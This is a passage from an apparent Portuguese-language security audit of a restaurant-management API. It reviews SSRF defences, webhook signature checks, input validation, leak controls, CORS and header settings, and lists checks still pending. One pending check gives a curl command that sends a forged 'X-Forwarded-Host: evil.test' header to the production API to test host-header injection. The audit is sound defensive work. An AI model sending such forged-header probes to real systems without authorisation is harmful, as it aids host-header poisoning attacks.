| IPv6 | **só global unicast** (`2000::/3`), bloqueando de uma vez loopback, link-local, ULA, multicast, IPv4-mapped — inclusive a forma hex `::ffff:7f00:1`; mais 6to4, NAT64, doc e benchmark |
| Resolução DNS validada | `dnsLookup(all: true)` e rejeita se **qualquer** endereço resolvido for privado |
| **DNS rebinding** | **Imune**: o endereço resolvido é fixado no socket via `lookup: (…) => callback(null, target.address, target.family)`. A conexão vai para o IP já validado, não para uma nova resolução |
| Redirects | `redirect: 'error'` no transporte de integrações; o cliente de webhook não segue redirect |
| Limite de corpo enviado | 256 KB |
| Limite de resposta | `WEBHOOK_MAX_RESPONSE_BYTES` (64 KB), checado por `content-length` **e** acumulado por chunk |
| Timeout absoluto | deadline propagado por todas as etapas (`beforeDeadline`, timers com `unref`) |
| Justiça entre tenants | `WebhookFairScheduler` com semáforo global (20) e por tenant (2) — um tenant não monopoliza a saída |
| Cabeçalhos | `maxHeaderSize` 16 KB, `maxHeadersCount` 100 |

Os outros clientes HTTP de saída **não** são SSRF: todas as URLs base são constantes hardcoded —
`https://merchant-api.ifood.com.br` ([ifood.adapter.ts:27](restaurant-os/services/api/src/integrations/adapters/ifood.adapter.ts)),
`https://api.nuvemfiscal.com.br` / sandbox / auth
([nuvem-fiscal.adapter.ts:15-17](restaurant-os/services/api/src/integrations/adapters/nuvem-fiscal.adapter.ts)),
e Nominatim/OSRM por variável de ambiente com a parte do usuário sob `encodeURIComponent`
([geocoding-provider.ts:32](restaurant-os/services/api/src/delivery/geocoding-provider.ts)).

## Webhooks de entrada — dois padrões, ambos corretos
1. **Integrações** ([integration-provider-webhook.service.ts:55-108](restaurant-os/services/api/src/webhooks/integration-provider-webhook.service.ts)):
   HMAC sobre o `rawBody` preservado (`rawBody: true` no bootstrap justamente para isso), ligado a
   `provider` + `publicId` + `providerEventId` + `timestamp`, comparado com `timingSafeEqual`
   ([partner-api.crypto.ts:146](restaurant-os/services/api/src/partner-api/partner-api.crypto.ts)),
   janela anti-replay de 300 s configurável, segredo por conexão em store selado com revisão,
   rotação com 32 bytes aleatórios, e **resposta idêntica** para conexão inexistente, versão obsoleta
   e assinatura inválida (sem oráculo).
2. **PagSeguro** ([pagseguro-webhook.controller.ts](restaurant-os/services/api/src/payments/pagseguro-webhook.controller.ts)):
   **anti-spoof por construção** — o corpo só informa *qual* cobrança olhar; quem decide "pago" é a
   re-consulta autenticada ao provedor. Um payload forjado dispara, no máximo, um
   `paymentCharge.findFirst` que retorna vazio e encerra
   ([payment-charges.service.ts:243-254](restaurant-os/services/api/src/payments/payment-charges.service.ts)).
   Isso é mais robusto que HMAC isolado, porque não depende de um segredo compartilhado.

## Validação de entrada — forte na borda
`ValidationPipe` global com `whitelist: true, forbidNonWhitelisted: true, transform: true`
([api.bootstrap.ts:93-99](restaurant-os/services/api/src/api.bootstrap.ts)). Consequência prática:
**mass assignment é impossível** — um campo não declarado no DTO faz a requisição falhar com 400, em
vez de ser silenciosamente persistido.

Levantei as exceções: apenas **8 handlers** (de 356) recebem corpo sem DTO decorado, e **5** recebem
query param cru:

| Handler | Corpo/param | Avaliação |
|---|---|---|
| `auth.controller.ts:284` `impersonate` | `{ userId?, reason? }` | Super-admin + step-up; `String(body?.userId ?? '')` e o alvo é validado no banco |
| `billing-platform.controller.ts:19` | `unknown` | Super-admin; recibo de evento de billing |
| `integrations.controller.ts:62` | `{ secret? }` | Segredo de integração; **candidato a DTO com tamanho/formato** |
| `integrations.controller.ts:179` | `{ confirm?, reason? }` | Confirmação textual |
| `integrations-platform.controller.ts:23` | `{ environmentRef? }` | Super-admin |
| `onboarding.controller.ts:31` | `{ targetAt? }` | Data de meta |
| `pagseguro-webhook.controller.ts:22` | `unknown` | Correto por design (anti-spoof, extração defensiva com `slice(0,191)`) |
| `platform.controller.ts:63` | `{ email? }` | Super-admin |
| 4× `@Query('limit') rawLimit?: string` | — | Parseados e limitados nos services |
| `integrations.controller.ts:81` `@Query('q')` | busca livre | Prisma escapa; **candidato a limite de tamanho** |

Nenhuma dessas expõe injeção; a recomendação é uniformizar por consistência e para não abrir precedente.

## Vazamento em respostas e logs — controlado
- **Nenhum `.stack`** em todo `services/api/src` → nunca há stack trace em resposta nem em log.
- Sem filtro global de exceção customizado, o padrão do Nest devolve `{statusCode:500, message:
  "Internal server error"}` para erros não-HTTP, sem detalhe interno. O único filtro é
  `PartnerProblemDetailsFilter`, escopado à API pública (RFC 7807).
- `passwordHash` é removido explicitamente por `safe()`
  ([users.service.ts:593-595](restaurant-os/services/api/src/users/users.service.ts)); toda leitura
  de usuário para resposta usa `select` explícito.
- Varredura por `passwordHash|tokenHash|secretCiphertext|webhookSecretRef|secretRef` em controllers e
  services: **todas** as ocorrências são uso interno (verificar, hashear, gravar, resolver segredo) —
  nenhuma retorna ao cliente.
- URL de webhook no `AuditLog` é minimizada por `auditSafeUrl()`: guarda origem, contagem de
  segmentos, flag de query e um fingerprint SHA-256 truncado — **não** o path, porque *"webhook
  vendors commonly encode an authentication token in the path"*. Detalhe fino e correto.

## Configuração — o que está bem
- **CORS**: allowlist explícita, `credentials: true`, **nunca `*`**, **nunca reflexão de Origin**
  ([api.bootstrap.ts:43-62](restaurant-os/services/api/src/api.bootstrap.ts)). Com allowlist vazia o
  comportamento é fechado.
- **Headers da API**: HSTS 1 ano + subdomínios, CSP `default-src 'self'` com `frame-ancestors 'none'`,
  `object-src 'none'`, `script-src-attr 'none'`, `referrerPolicy: no-referrer`.
- **Segredos em produção**: `superRefine` exige JWT ≥32 caracteres, `JWT_ACCESS_SECRET ≠
  JWT_REFRESH_SECRET`, `MFA_ENCRYPTION_KEY` presente, coerência entre chave/versão anterior e atual
  ([env.schema.ts:750-816](restaurant-os/services/api/src/config/env.schema.ts)). O `env.schema.ts`
  tem 1.124 linhas de validação Zod — o rigor de configuração aqui é acima do normal.
- **Source maps**: `check:web:security` falha o CI se qualquer `.map` aparecer no `dist`, e também
  rejeita script inline no `index.html` de produção
  ([check-web-security-baseline.mjs](restaurant-os/scripts/check-web-security-baseline.mjs)).
- **`DEBUG`/modo dev**: a CSP estrita só é injetada no build (`apply: 'build'`), o que é a decisão
  certa — o HMR do Vite precisa de inline/eval em dev, e produção não herda essa folga.
- **Infra local**: `docker-compose.yml` e o compose de observabilidade prendem **todas** as portas a
  `127.0.0.1` (Postgres, Redis, Tempo, OTel, Alertmanager, Blackbox, Prometheus, Grafana — 8
  verificados). Nenhum serviço de infra exposto na rede.
- **IaC**: não há Terraform/CloudFormation, nem bucket S3, nem security group — a infra é declarada em
  6 arquivos `railway.json` com comandos de build/start e preflight. Não há superfície de "bucket
  público" ou "credencial com privilégio excessivo" para auditar.
- **TLS**: terminado pela Railway; a API declara HSTS. Não há redirect HTTP→HTTPS no nível da
  aplicação (é do proxy) — ver **B2** para a lacuna do frontend.

---

## O que não pude verificar nesta fase

| Item | Por que | Como verificar |
|---|---|---|
| Cabeçalhos HTTP realmente servidos em produção (API e frontend) | Exige requisição ao ambiente real | `curl -sI https://<api>/api/health` e `curl -sI https://<web>/`; ou securityheaders.com |
| Se o Postgres da Railway cifra em repouso e se os backups são cifrados | Detalhe do provedor | Painel Railway → Postgres → encryption; e conferir `scripts/postgres-backup.mjs` quanto ao destino |
| Se `CORS_ORIGIN` de produção é o domínio real (B8) | Sem acesso às variáveis | `railway variables` no serviço `api` |
| Quanta PII de texto livre realmente chega à Anthropic (B7) | Precisa de amostragem de prompts reais | Consultar `AiPromptLog` em produção com os padrões de PII e medir a taxa de escape |
| Exploitabilidade dos advisories do `react-router` sob uso real | Análise estática indica não-alcançável; confirmação exige teste | Após bumpar para 7.18.0 o ponto fica encerrado — a correção é mais barata que a prova |
| Se algum proxy à frente da API repassa `X-Forwarded-Host` (relacionado a A12) | Depende da topologia de rede real | `curl -H 'X-Forwarded-Host: evil.test' https://<api>/api/health -i` e observar |

---

*Próxima fase: `03-performance.md` — performance e agilidade.*
